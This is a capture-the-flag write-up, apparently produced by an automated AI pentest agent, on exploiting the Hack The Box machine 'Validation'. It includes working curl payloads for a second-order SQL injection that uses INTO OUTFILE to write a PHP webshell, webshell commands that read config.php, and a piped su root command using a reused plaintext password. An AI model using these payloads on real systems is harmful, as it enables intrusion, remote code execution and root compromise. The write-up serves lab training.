# Validation (HTB machine 382)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T13:02:28Z, IP `10.129.95.235`
- **ArTeX task** 37
- **User flag** `dcfa10abf889c545f5b28f14a26e9c58` — accepted
- **Root flag** `4b9b9688a62bd14f70dfea91b6c58f8c` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.95.235`.
- ArTeX task `37`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Second-order SQL injection in registration 'country' parameter -> file write -> PHP webshell RCE (finding #71, `sql_injection`)
  - **high** — Application database password reused as system root password (su root -> uid 0) (finding #72, `weak_credentials`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.95.235 — port 80 (Apache 2.4.48, PHP 7.4.23), port 22 (SSH), port 8080 (nginx reverse proxy; irrelevant to this finding). (finding #71)
- Interface/parameter: POST / form field country (stored), rendered/queried by GET /account.php; also username is the same form but not required for the injection. (finding #71)
- Sink: /var/www/html/account.php line 33 (players query built from the stored country value). (finding #71)
- Backend: MariaDB 10.5.11 at 127.0.0.1, database registration, table registration(username, userhash, country, regtime), OS user mysql. (finding #71)
- Resulting artifact: /var/www/html/shell.php (webshell, world-executable by Apache). (finding #71)
- Related but distinct finding: #503 (application DB password reused as OS root password) — referenced, not duplicated here. (finding #71)
- Host 10.129.95.235 (HTB "Validation", Linux), ports 22/80/8080. (finding #72)
- File: /var/www/html/config.php (mode readable by the web user) — source of the secret. (finding #72)
- Interfaces: local su (PAM unix), MySQL uhc@localhost, and any code-execution context reachable by www-data (the /shell.php webshell written via the SQLi INTO OUTFILE). (finding #72)
- Accounts: OS root (password identical to app DB password), MySQL uhc@localhost (plaintext credential + full privileges). (finding #72)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #71 (critical, `sql_injection`) — Second-order SQL injection in registration 'country' parameter -> file write -> PHP webshell RCE**
- **Attack path:** An unauthenticated second-order SQL injection in the country field of the registration form at POST http://10.129.95.235/ ("UHC – September Qualifiers" app). The value is stored in registration.registration and later concatenated into a SELECT by /account.php (sink at line 33), so a registration alone yields attacker-controlled SQL as MySQL user uhc (GRANT ALL PRIVILEGES ON *.* + FILE). INTO OUTFILE then plants <?php system($_GET['x']); ?> in the web root and achieves remote code execution as www-data.
- **Reproduction / commands:** (1) Register with a benign baseline and confirm the profile renders the stored country: curl -s --noproxy '*' -i -X POST http://10.129.95.235/ -d 'username=testu&country=Brazil' → 302 Found, Set-Cookie: <redacted><md5(username)>, Location: /account.php. (2) Fetch the profile (cookie is md5("testu") = <hex omitted>): curl -s --noproxy '*' -b 'user=<hex omitted>' http://10.129.95.235/account.php → Other Players In Brazil and <li class='text-white'>testu</li>. (3) Prove the injection (one column): curl -s --noproxy '*' -X POST http://10.129.95.235/ --data-urlencode 'username=u2' --data-urlencode "country=Brazil' UNION SELECT 'pwned'-- -" then curl -s --noproxy '*' -b 'user=<Set-Cookie value>' http://10.129.95.235/account.php | … (4) Write the webshell via the same stored field: curl -s --noproxy '*' -X POST http://10.129.95.235/ --data-urlencode 'username=u4' --data-urlencode "country=Brazil' UNION SELECT \"<?php system(\$_GET['x']); ?>\" INTO OUTFILE \"/var/www/html/shell.php\"-- -" then curl -s …

**Finding #72 (high, `weak_credentials`) — Application database password reused as system root password (su root -> uid 0)**
- **Attack path:** The MySQL application account uhc uses the plaintext password uhc-9qual-global-pw, stored in world-readable form in /var/www/html/config.php. That exact string is also the operating-system password of the root account on the host (10.129.95.235, HTB "Validation"), so any process running as the web user www-data — e.g. the PHP webshell obtained through the second-order SQL injection — can run su root and become uid=0(root).
- **Reproduction / commands:** (1) Obtain any command execution as www-data. In this engagement that was the webshell dropped through the second-order SQLi in the country field of the registration form: POST / with country=Brazil' UNION SELECT "<?php system($_GET['x']); ?>" INTO OUTFILE … (2) Read the application configuration to recover the credential: GET /shell.php?x=cat%20/var/www/html/config.php → $username = "uhc"; $password = "uhc-9qual-global-pw"; (3) Reuse it against the local root account (no TTY/pty needed on this host): GET /shell.php?x=printf 'uhc-9qual-global-pw\n' | su root -c "id; cat /root/root.txt" → Password: <redacted>) gid=0(root) groups=0(root) followed by <hex omitted>. (4) (Optional corroboration) confirm the same secret is the DB credential and carries full privileges: mysql -u uhc -puhc-9qual-global-pw -e "show grants;" → GRANT ALL PRIVILEGES ON *.* TO \uhc\@\localhost\.

### Privilege escalation

- **Finding #71 (critical) — Second-order SQL injection in registration 'country' parameter -> file write -> PHP webshell RCE:** An unauthenticated second-order SQL injection in the country field of the registration form at POST http://10.129.95.235/ ("UHC – September Qualifiers" app). The value is stored in registration.registration and later concatenated into a SELECT by /account.php (sink at line 33), so a registration alone yields attacker-controlled SQL as MySQL user uhc (GRANT ALL PRIVILEGES ON *.* + FILE). INTO OUTFILE then plants <?php system($_GET['x']); ?> in the web root and achieves remote …
- **Finding #72 (high) — Application database password reused as system root password (su root -> uid 0):** The MySQL application account uhc uses the plaintext password uhc-9qual-global-pw, stored in world-readable form in /var/www/html/config.php. That exact string is also the operating-system password of the root account on the host (10.129.95.235, HTB "Validation"), so any process running as the web user www-data — e.g. the PHP webshell obtained through the second-order SQL injection — can run su root and become uid=0(root).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 382).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=37` has status `done`, completed `2026-11-26T13:12:10.324219+00:00`.
- Findings recorded for this task: 2 (finding IDs #71, #72).
- Measured impact recorded in finding reports: #71: Executed live against the target on 2026-11-26 (all figures from command output, no estimation): Column count: 1 of 1 UNION probes succeeded — a one-column UNION SELECT 'pwned' added exactly one injected <li> (pwned) to a list that already held 6 stored rows. Multi-column … | #72: 1 of 1 su root attempts succeeded: printf 'uhc-9qual-global-pw\n' | su root -c "id; cat /root/root.txt" returned uid=0(root) gid=0(root) groups=0(root) and the real root flag <hex omitted> (32-byte content read end to end, exit status EXIT=0). 2 of 2 remote SSH login attempts …

### Source references

- Queue entry: `notes/queue.json` (id 382, slug `validation-382`, state `solved`, retired `true`).
- Task record: `data/tasks/37/` (5 files; task name `HTB Validation (10.129.95.235)`).
- Local ARTEX task DB findings: #71, #72.
- Captured transcripts: `data/transcripts/conv-72.jsonl`, `data/transcripts/conv-73.jsonl`, `data/transcripts/exp37-planner.jsonl`, `data/transcripts/exp37-worker-i498.jsonl`, `data/transcripts/exp37-worker-i504.jsonl`, `data/transcripts/exp37-worker-i506.jsonl`, `data/transcripts/exp37-worker-i508.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 96 blobs referencing `10.129.95.235`.
- Historical ARTEX run log: `.work/logs/box-382.log` (main checkout).
